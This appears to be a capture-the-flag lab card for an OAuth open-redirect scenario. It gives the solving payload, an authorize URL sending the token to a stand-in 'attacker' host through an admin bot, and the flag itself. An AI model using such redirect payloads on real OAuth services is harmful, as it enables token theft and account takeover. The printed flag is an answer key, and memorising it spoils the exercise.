# Scenario 059 — OAuth open redirect_uri allows token theft

**Port:** 8059 · **Difficulty:** hard · **Mode:** black-box · **Vuln:** OAUTH-OPEN

Submit `http://127.0.0.1:80/oauth/authorize?redirect_uri=http://attacker/cb` to /report — bot follows it as admin.

## Flag
`FLAG{c8da66961eaf5bd1fb5148f0e23e2c71}`
